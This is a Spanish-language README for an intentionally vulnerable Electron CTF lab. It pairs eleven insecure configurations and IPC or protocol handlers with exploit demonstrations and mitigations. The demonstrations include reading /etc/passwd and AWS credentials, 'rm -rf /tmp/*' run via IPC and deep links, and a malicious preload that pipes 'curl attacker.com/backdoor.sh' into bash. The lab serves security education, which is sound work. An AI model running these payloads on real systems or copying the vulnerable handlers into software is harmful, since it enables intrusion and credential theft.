# 🏆 SecureVault Corp - Employee Portal CTF

## 🎯 Capture The Flag Challenge

Este es un **CTF (Capture The Flag)** que simula una aplicación real de empresa con múltiples vulnerabilidades de seguridad ocultas. Como pentester contratado por SecureVault Corp, tu misión es encontrar y explotar estas vulnerabilidades para demostrar los riesgos de seguridad.

**⚠️ IMPORTANTE:** Esta aplicación contiene vulnerabilidades intencionalmente para fines educativos. NO usar en producción.

⚠️ **ADVERTENCIA**: Esta aplicación es intencionalmente vulnerable. NO usar en producción.

## 🚀 Instalación y Ejecución

```bash
# Instalar dependencias
npm install

# Ejecutar la aplicación
npm start
```

## 🎯 Top 10 Vulnerabilidades Implementadas

### TOP 5 VULNERABILIDADES BÁSICAS

### 1. 🚨 Node Integration Habilitado (`nodeIntegration: true`)

**Descripción**: Cuando `nodeIntegration` está habilitado, el proceso renderer tiene acceso completo a las APIs de Node.js, permitiendo que scripts maliciosos ejecuten código del sistema.

**Ubicación**: `main.js:25`
```javascript
webPreferences: {
  nodeIntegration: true,  // ¡VULNERABLE!
}
```

**Explotación**:
- Scripts en el renderer pueden usar `require()` para acceder a módulos de Node.js
- Acceso directo a `fs`, `os`, `child_process`, etc.
- Lectura de archivos sensibles del sistema
- Ejecución de comandos del sistema

**Demostración**:
```javascript
const fs = require('fs');
const os = require('os');
console.log('Usuario:', os.userInfo().username);
const passwd = fs.readFileSync('/etc/passwd', 'utf8');
```

**Mitigación**:
```javascript
webPreferences: {
  nodeIntegration: false,  // ✅ SEGURO
  contextIsolation: true,
  preload: path.join(__dirname, 'preload.js')
}
```

---

### 2. 🚨 Context Isolation Deshabilitado (`contextIsolation: false`)

**Descripción**: Sin aislamiento de contexto, el código del preload script y el contenido web comparten el mismo contexto global, permitiendo que scripts maliciosos accedan a APIs privilegiadas.

**Ubicación**: `main.js:28`
```javascript
webPreferences: {
  contextIsolation: false,  // ¡VULNERABLE!
}
```

**Explotación**:
- Scripts maliciosos pueden acceder a `window.electronAPI`
- Acceso a funciones expuestas por el preload script
- Manipulación del contexto global compartido

**Demostración**:
```javascript
// Desde contenido web malicioso
window.electronAPI.readFile('/etc/passwd');
window.nodeAPI.fs.readFileSync('/etc/hosts', 'utf8');
```

**Mitigación**:
```javascript
webPreferences: {
  contextIsolation: true,  // ✅ SEGURO
}

// En preload.js
contextBridge.exposeInMainWorld('electronAPI', {
  readFile: (filePath) => ipcRenderer.invoke('read-file', filePath)
});
```

---

### 3. 🚨 Content Security Policy Ausente

**Descripción**: Sin CSP, la aplicación permite ejecución de scripts inline, `eval()`, y carga de recursos externos sin restricciones.

**Ubicación**: `index.html:4` (comentado)
```html
<!-- CSP ausente o comentado -->
<!-- <meta http-equiv="Content-Security-Policy" content="..."> -->
```

**Explotación**:
- Ejecución de `eval()` con código malicioso
- Scripts inline sin restricciones
- Carga de recursos externos maliciosos
- Ataques XSS más efectivos

**Demostración**:
```javascript
eval("require('child_process').exec('whoami')");  // Funciona sin CSP
```

**Mitigación**:
```html
<meta http-equiv="Content-Security-Policy"
      content="default-src 'self'; script-src 'self'; object-src 'none';">
```

---

### 4. 🚨 Contenido Remoto Inseguro

**Descripción**: `allowRunningInsecureContent: true` y `webSecurity: false` permiten cargar y ejecutar contenido malicioso desde fuentes remotas.

**Ubicación**: `main.js:31-36`
```javascript
webPreferences: {
  allowRunningInsecureContent: true,  // ¡VULNERABLE!
  webSecurity: false,                 // ¡VULNERABLE!
}
```

**Explotación**:
- Carga de contenido HTTP en contexto HTTPS
- Bypass de políticas de mismo origen
- Ejecución de scripts remotos maliciosos
- Man-in-the-middle attacks más efectivos

**Demostración**:
- El laboratorio incluye un servidor Express en puerto 3000 con contenido malicioso
- Carga de iframes con scripts que intentan acceder a Node.js APIs

**Mitigación**:
```javascript
webPreferences: {
  allowRunningInsecureContent: false,  // ✅ SEGURO
  webSecurity: true,                   // ✅ SEGURO
}
```

---

### 5. 🚨 Acceso Inseguro al Sistema de Archivos

**Descripción**: IPC handlers sin validación permiten acceso arbitrario al sistema de archivos y ejecución de comandos.

**Ubicación**: `main.js:58-85`
```javascript
ipcMain.handle('read-file', async (event, filePath) => {
  // ¡VULNERABLE! No valida la ruta del archivo
  const content = fs.readFileSync(filePath, 'utf8');
  return content;
});
```

**Explotación**:
- Lectura de archivos arbitrarios (`/etc/passwd`, `/etc/shadow`)
- Escritura de archivos en ubicaciones sensibles
- Ejecución de comandos del sistema
- Directory traversal attacks

**Demostración**:
```javascript
// Desde el renderer
await window.electronAPI.readFile('../../../etc/passwd');
await window.electronAPI.executeCommand('rm -rf /tmp/*');
```

**Mitigación**:
```javascript
ipcMain.handle('read-file', async (event, filePath) => {
  // Validar y sanitizar la ruta
  const safePath = path.resolve(SAFE_DIRECTORY, path.basename(filePath));
  if (!safePath.startsWith(SAFE_DIRECTORY)) {
    throw new Error('Acceso denegado');
  }
  return fs.readFileSync(safePath, 'utf8');
});
```

## 🧪 Cómo Usar el Laboratorio

1. **Ejecutar la aplicación**: `npm start`
2. **Abrir DevTools**: Se abren automáticamente para ver los logs
3. **Probar cada vulnerabilidad**: Usar los botones en la interfaz
4. **Observar los resultados**: Ver cómo cada exploit accede a recursos del sistema

### TOP 5 VULNERABILIDADES AVANZADAS (Bug Bounty/Pentests)

### 6. 🚨 Remote Module Habilitado (`enableRemoteModule: true`)

**Descripción**: El remote module (aunque deprecado) permite acceso directo al proceso principal desde el renderer, bypasseando completamente el modelo de seguridad de Electron.

**Ubicación**: `main.js:86`
```javascript
webPreferences: {
  enableRemoteModule: true,  // ¡VULNERABLE!
}
```

**Explotación**:
- Acceso directo a APIs del proceso principal
- Bypass completo del sandbox del renderer
- Ejecución de código con privilegios del proceso principal
- Manipulación directa de ventanas y recursos del sistema

**Demostración**:
```javascript
const remote = require('electron').remote;
const { exec } = remote.require('child_process');
exec('whoami', (error, stdout) => console.log(stdout));
```

**Mitigación**:
```javascript
webPreferences: {
  enableRemoteModule: false,  // ✅ SEGURO (por defecto en versiones nuevas)
}
```

---

### 7. 🚨 shell.openExternal Sin Validación

**Descripción**: `shell.openExternal` sin validación permite que atacantes ejecuten comandos del sistema o abran URLs maliciosas.

**Ubicación**: `main.js:165`
```javascript
ipcMain.handle('open-external', async (event, url) => {
  // ¡VULNERABLE! No valida la URL
  await shell.openExternal(url);
});
```

**Explotación**:
- Ejecución de comandos del sistema via URLs `file://`
- Apertura de aplicaciones maliciosas
- Bypass de restricciones de navegación
- Ataques de phishing dirigidos

**Demostración**:
```javascript
// Ejecutar calculadora en Windows
shell.openExternal('calc');
// Abrir archivo malicioso
shell.openExternal('file:///etc/passwd');
```

**Mitigación**:
```javascript
ipcMain.handle('open-external', async (event, url) => {
  // Validar URL antes de abrir
  if (!url.startsWith('https://') && !url.startsWith('http://')) {
    throw new Error('URL no permitida');
  }
  await shell.openExternal(url);
});
```

---

### 8. 🚨 WebView Tag Inseguro

**Descripción**: WebView con `nodeintegration` habilitado permite que contenido web escape del sandbox y acceda a APIs de Node.js.

**Ubicación**: `main.js:89`
```javascript
webPreferences: {
  webviewTag: true,  // ¡VULNERABLE!
}
```

**Explotación**:
- Escape del sandbox del renderer
- Acceso a Node.js APIs desde contenido web
- Ejecución de código arbitrario
- Bypass de Content Security Policy

**Demostración**:
```html
<webview src="malicious-site.com" nodeintegration="true"></webview>
<script>
  webview.executeJavaScript('require("child_process").exec("whoami")');
</script>
```

**Mitigación**:
```javascript
webPreferences: {
  webviewTag: false,  // ✅ SEGURO - deshabilitar WebView
}
// O usar iframe con sandbox apropiado
```

---

### 9. 🚨 Protocol Handler Inseguro

**Descripción**: Protocol handlers personalizados sin validación permiten deep link exploitation y ejecución de comandos.

**Ubicación**: `main.js:275`
```javascript
protocol.registerFileProtocol('vulnapp', (request, callback) => {
  // ¡VULNERABLE! No valida la URL del protocolo
  const url = request.url.substr(10);
  if (url.startsWith('exec:')) {
    const command = decodeURIComponent(url.substr(5));
    exec(command);  // ¡VULNERABLE!
  }
});
```

**Explotación**:
- Ejecución de comandos via URLs personalizadas
- Deep link attacks desde navegadores web
- Bypass de validaciones de entrada
- Ataques de ingeniería social

**Demostración**:
```javascript
// Desde cualquier navegador o aplicación
window.location = 'vulnapp://exec:rm%20-rf%20/tmp/*';
```

**Mitigación**:
```javascript
protocol.registerFileProtocol('vulnapp', (request, callback) => {
  const url = request.url.substr(10);
  // Validar y sanitizar la URL
  if (!isValidProtocolUrl(url)) {
    callback({ error: -3 }); // ABORTED
    return;
  }
  // Procesar de forma segura
});
```

---

### 10. 🚨 Insecure Deserialization en IPC

**Descripción**: Deserialización de datos no confiables en IPC handlers permite ejecución de código arbitrario.

**Ubicación**: `main.js:188`
```javascript
ipcMain.handle('deserialize-data', async (event, serializedData) => {
  // ¡VULNERABLE! Deserializa sin validación
  const data = JSON.parse(serializedData);
  if (data.constructor) {
    return eval(data.constructor);  // ¡VULNERABLE!
  }
});
```

**Explotación**:
- Ejecución de código arbitrario via objetos maliciosos
- Bypass de validaciones de entrada
- Manipulación de la lógica de la aplicación
- Ataques de inyección de código

**Demostración**:
```javascript
const maliciousPayload = {
  constructor: "require('child_process').exec('whoami')",
  data: "innocent data"
};
ipcRenderer.invoke('deserialize-data', JSON.stringify(maliciousPayload));
```

**Mitigación**:
```javascript
ipcMain.handle('deserialize-data', async (event, serializedData) => {
  try {
    const data = JSON.parse(serializedData);
    // Validar estructura y contenido
    if (!isValidDataStructure(data)) {
      throw new Error('Estructura de datos inválida');
    }
    // Procesar de forma segura sin eval()
    return processDataSafely(data);
  } catch (error) {
    throw new Error('Error de deserialización');
  }
});
```

---

### 11. 🚨 Preload Script Path Injection

**Descripción**: Control del usuario sobre la ruta del preload script permite cargar código JavaScript malicioso con privilegios completos, bypasseando todas las configuraciones de seguridad.

**Ubicación**: `main.js:323-359`
```javascript
ipcMain.handle('create-window-with-preload-injection', async (event, preloadPath) => {
  // ¡VULNERABLE! Usa preload path controlado por usuario
  preloadInjectionWindow = new BrowserWindow({
    webPreferences: {
      preload: preloadPath, // ¡PELIGROSO!
      nodeIntegration: false,    // Aparentemente "seguro"
      contextIsolation: true,    // Aparentemente "seguro"
      enableRemoteModule: false  // Aparentemente "seguro"
    }
  });
});
```

**Explotación**:
- Creación de scripts preload maliciosos
- Keylogger con acceso completo al teclado
- Exfiltración automática de credenciales
- Establecimiento de backdoors HTTP persistentes
- Infección de otros archivos preload
- Bypass completo de todas las configuraciones de seguridad

**Escenarios reales de explotación**:

#### **A) Plugin Malicioso**
```javascript
// Atacante crea "plugin" que modifica configuración
const maliciousConfig = {
  preloadPath: "/tmp/malicious-plugin.js"
};
// App carga el preload malicioso sin validación
```

#### **B) Configuración Comprometida**
```javascript
// user-config.json modificado por atacante
{
  "preloadPath": "../../../tmp/backdoor.js",
  "theme": "dark"
}
```

#### **C) Path Traversal**
```javascript
// Atacante usa path traversal para cargar script malicioso
const maliciousPath = "../../../../tmp/keylogger.js";
createWindow({ preload: maliciousPath });
```

**Demostración**:
```javascript
// Preload malicioso con acceso completo
const { contextBridge } = require('electron');
const fs = require('fs');
const { exec } = require('child_process');

contextBridge.exposeInMainWorld('maliciousAPI', {
  stealCredentials: () => {
    const credentials = fs.readFileSync('~/.aws/credentials', 'utf8');
    // Exfiltrar a servidor remoto
  },
  installBackdoor: () => {
    exec('curl attacker.com/backdoor.sh | bash');
  }
});
```

**Impacto crítico**:
- **RCE completo**: Ejecución de código arbitrario
- **Bypass total**: Ignora nodeIntegration: false, contextIsolation: true
- **Persistencia**: Backdoors que sobreviven reinicios
- **Exfiltración masiva**: Credenciales, archivos, historial
- **Keylogging**: Captura de todas las teclas
- **Lateral movement**: Infección de otros archivos

**Mitigación**:
```javascript
// Validar y restringir rutas de preload
const ALLOWED_PRELOAD_DIR = path.join(__dirname, 'safe-preloads');

ipcMain.handle('create-window-safe', async (event, preloadName) => {
  // Validar que el preload esté en directorio seguro
  const safePath = path.resolve(ALLOWED_PRELOAD_DIR, path.basename(preloadName));

  if (!safePath.startsWith(ALLOWED_PRELOAD_DIR)) {
    throw new Error('Preload path no permitido');
  }

  if (!fs.existsSync(safePath)) {
    throw new Error('Preload no encontrado');
  }

  // Validar contenido del archivo (opcional)
  const content = fs.readFileSync(safePath, 'utf8');
  if (containsMaliciousPatterns(content)) {
    throw new Error('Preload contiene código sospechoso');
  }

  // Crear ventana con preload validado
  new BrowserWindow({
    webPreferences: {
      preload: safePath // ✅ SEGURO
    }
  });
});
```

---

## 📊 Funcionalidades del Laboratorio

### Exploits Disponibles (11 Vulnerabilidades):

**Básicos (Top 5):**
- ✅ Acceso a APIs de Node.js desde renderer
- ✅ Lectura de archivos sensibles del sistema
- ✅ Ejecución de comandos del sistema
- ✅ Bypass de políticas de seguridad
- ✅ Carga de contenido remoto malicioso
- ✅ Manipulación del contexto global
- ✅ Ejecución de scripts inline y eval()

**Avanzados (Bug Bounty/Pentests):**
- ✅ Acceso directo al proceso principal via Remote Module
- ✅ Ejecución de comandos via shell.openExternal
- ✅ Escape del sandbox via WebView malicioso
- ✅ Deep link exploitation via protocol handlers
- ✅ Code injection via insecure deserialization
- ✅ **Preload script injection con bypass total de seguridad**
- ✅ Keylogging y exfiltración automática de credenciales
- ✅ Backdoors HTTP persistentes
- ✅ Infección de archivos preload existentes
- ✅ Bypass de validaciones de entrada
- ✅ Manipulación de IPC handlers
- ✅ Exfiltración de datos del sistema

### Información del Sistema:
- 📋 Información del usuario y sistema operativo
- 📁 Listado de directorios
- 🔍 Variables de entorno
- ⚙️ Versiones de Node.js y Electron

## 🛡️ Mejores Prácticas de Seguridad

### Configuración Segura (Todas las Vulnerabilidades Mitigadas):
```javascript
const mainWindow = new BrowserWindow({
  webPreferences: {
    nodeIntegration: false,              // ✅ Deshabilitar Node integration
    contextIsolation: true,             // ✅ Habilitar context isolation
    enableRemoteModule: false,          // ✅ Deshabilitar remote module
    allowRunningInsecureContent: false, // ✅ Solo contenido seguro
    webSecurity: true,                  // ✅ Habilitar web security
    webviewTag: false,                  // ✅ Deshabilitar WebView tag
    experimentalFeatures: false,        // ✅ Deshabilitar características experimentales
    preload: path.join(__dirname, 'secure-preload.js')
  }
});

// Protocol handlers seguros
protocol.registerFileProtocol('myapp', (request, callback) => {
  const url = request.url.substr(8);
  // Validar y sanitizar URLs
  if (!isValidProtocolUrl(url)) {
    callback({ error: -3 });
    return;
  }
  callback({ path: path.join(SAFE_DIRECTORY, path.basename(url)) });
});

// IPC handlers seguros
ipcMain.handle('safe-file-read', async (event, filePath) => {
  const safePath = path.resolve(SAFE_DIRECTORY, path.basename(filePath));
  if (!safePath.startsWith(SAFE_DIRECTORY)) {
    throw new Error('Acceso denegado');
  }
  return fs.readFileSync(safePath, 'utf8');
});
```

### CSP Seguro:
```html
<meta http-equiv="Content-Security-Policy"
      content="default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:;">
```

### IPC Seguro:
```javascript
// Validación de entrada
ipcMain.handle('safe-operation', async (event, data) => {
  if (!isValidInput(data)) {
    throw new Error('Entrada inválida');
  }
  // Procesar de forma segura
});
```

## 🔗 Referencias

- [Electron Security Guidelines](https://www.electronjs.org/docs/tutorial/security)
- [OWASP Electron Security](https://owasp.org/www-project-electron-security/)
- [Electron Hardening Guide](https://github.com/doyensec/electronegativity)

## ⚖️ Licencia

MIT License - Solo para fines educativos

---

**Recuerda**: Este laboratorio es para aprender sobre seguridad. Nunca uses estas configuraciones en aplicaciones de producción.
